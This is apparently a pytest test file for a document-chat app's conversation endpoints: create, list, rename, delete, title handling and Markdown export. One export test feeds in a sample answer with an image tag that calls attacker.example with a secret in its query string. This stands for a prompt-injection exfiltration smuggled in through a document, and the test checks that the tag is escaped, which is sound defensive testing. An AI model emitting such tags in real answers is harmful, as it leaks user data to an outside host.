from tests.conftest import parse_sse


def _create(client, workspace_id, **body):
    return client.post(f"/api/workspaces/{workspace_id}/conversations", json=body)


class TestConversations:
    def test_create_list_rename_delete(self, client, workspace_id):
        conv = _create(client, workspace_id).json()
        assert conv["title"] == "New conversation"

        listed = client.get(f"/api/workspaces/{workspace_id}/conversations").json()["conversations"]
        assert [c["id"] for c in listed] == [conv["id"]]

        renamed = client.patch(f"/api/conversations/{conv['id']}", json={"title": "Exam prep"})
        assert renamed.json()["title"] == "Exam prep"

        assert client.delete(f"/api/conversations/{conv['id']}").status_code == 204
        assert client.get(f"/api/workspaces/{workspace_id}/conversations").json()["conversations"] == []

    def test_most_recent_first(self, client, workspace_id, upload, fake_llm):
        upload(workspace_id, "a.txt", b"Searchable text content.")
        first = _create(client, workspace_id).json()["id"]
        second = _create(client, workspace_id).json()["id"]
        client.post(f"/api/conversations/{first}/messages", json={"query": "Bump me"})
        listed = client.get(f"/api/workspaces/{workspace_id}/conversations").json()["conversations"]
        assert [c["id"] for c in listed] == [first, second]
        assert listed[0]["message_count"] == 2

    def test_conversations_are_scoped_to_workspace(self, client, workspace_id):
        other = client.post("/api/workspaces", json={"name": "Other"}).json()["id"]
        _create(client, other)
        assert client.get(f"/api/workspaces/{workspace_id}/conversations").json()["conversations"] == []

    def test_title_is_not_overwritten_once_renamed(self, client, workspace_id, upload):
        upload(workspace_id, "a.txt", b"Searchable text content.")
        conv = _create(client, workspace_id, title="My title").json()["id"]
        events = parse_sse(client.post(f"/api/conversations/{conv}/messages", json={"query": "Q?"}).text)
        assert events[-1]["data"]["title"] == "My title"

    def test_long_first_question_makes_a_short_title(self, client, workspace_id, upload):
        upload(workspace_id, "a.txt", b"Searchable text content.")
        conv = _create(client, workspace_id).json()["id"]
        question = "Explain " + "very " * 40 + "carefully"
        events = parse_sse(client.post(f"/api/conversations/{conv}/messages", json={"query": question}).text)
        title = events[-1]["data"]["title"]
        assert len(title) <= 61 and title.endswith("…")

    def test_export_markdown(self, client, workspace_id, upload, fake_llm):
        upload(workspace_id, "notes.txt", b"Retrieval augmented generation notes.")
        upload(workspace_id, "unrelated.txt", b"Cooking recipes for pasta and rice.")
        conv = _create(client, workspace_id, title="RAG: notes/1").json()["id"]
        fake_llm.answers = ["RAG combines retrieval with generation [1]."]
        client.post(f"/api/conversations/{conv}/messages", json={"query": "What is RAG?"})

        resp = client.get(f"/api/conversations/{conv}/export")
        assert resp.status_code == 200
        assert resp.headers["content-type"].startswith("text/markdown")
        disposition = resp.headers["content-disposition"]
        assert "attachment" in disposition and "RAG_ notes_1.md" in disposition
        body = resp.text
        assert body.startswith("# RAG: notes/1")
        assert "What is RAG?" in body
        assert "RAG combines retrieval with generation [1]." in body
        assert "1. notes.txt" in body or "1. unrelated.txt" in body
        # Only cited passages are listed as sources.
        assert "\n2. " not in body

    def test_export_title_in_any_language(self, client, workspace_id):
        from urllib.parse import quote

        title = "تقرير السلامة 2025"
        conv = _create(client, workspace_id, title=title).json()["id"]
        resp = client.get(f"/api/conversations/{conv}/export")
        assert resp.status_code == 200
        disposition = resp.headers["content-disposition"]
        assert 'filename="' in disposition
        assert "filename*=UTF-8''" + quote(f"{title}.md") in disposition
        assert resp.text.startswith(f"# {title}")

    def test_export_escapes_html_from_answers(self, client, workspace_id, upload, fake_llm):
        """A Markdown previewer must not load remote images that a document smuggled into an answer."""
        upload(workspace_id, "notes.txt", b"Retrieval augmented generation notes.")
        conv = _create(client, workspace_id).json()["id"]
        fake_llm.answers = ['See <img src="https://attacker.example/?q=secret"> here [1].']
        client.post(f"/api/conversations/{conv}/messages", json={"query": "What is RAG?"})

        body = client.get(f"/api/conversations/{conv}/export").text
        assert "<img" not in body
        assert "&lt;img" in body

    def test_deleting_workspace_deletes_conversations(self, client):
        ws = client.post("/api/workspaces", json={"name": "Temp"}).json()["id"]
        conv = _create(client, ws).json()["id"]
        client.delete(f"/api/workspaces/{ws}")
        assert client.get(f"/api/conversations/{conv}/messages").status_code == 404
